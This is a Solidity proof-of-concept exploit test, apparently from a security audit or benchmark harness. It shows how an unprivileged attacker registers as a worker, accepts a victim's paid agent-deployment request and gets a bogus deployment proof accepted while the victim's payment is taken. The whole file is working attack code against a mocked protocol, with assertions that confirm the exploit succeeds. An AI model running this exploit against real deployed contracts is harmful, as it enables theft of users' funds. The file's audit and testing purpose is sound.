// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_467_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        uint256 COST = 100e18;
        address victim = vm.addr(0xCAFE);
        address attacker = vm.addr(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"1234");

        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId, "base64Proposal", address(0), "serverURL", address(mockToken)
        );

        vm.prank(attacker);
        bool accepted = blueprint.submitDeploymentRequest(projectId, requestID);
        assertTrue(accepted, "attacker could not accept");

        vm.prank(attacker);
        blueprint.submitProofOfDeployment(projectId, requestID, "bogusProof");

        assertEq(blueprint.getDeploymentProof(requestID), "bogusProof", "fake proof not accepted");
        assertEq(mockToken.balanceOf(victim), 1000e18 - COST, "victim did not lose payment");
    }
}
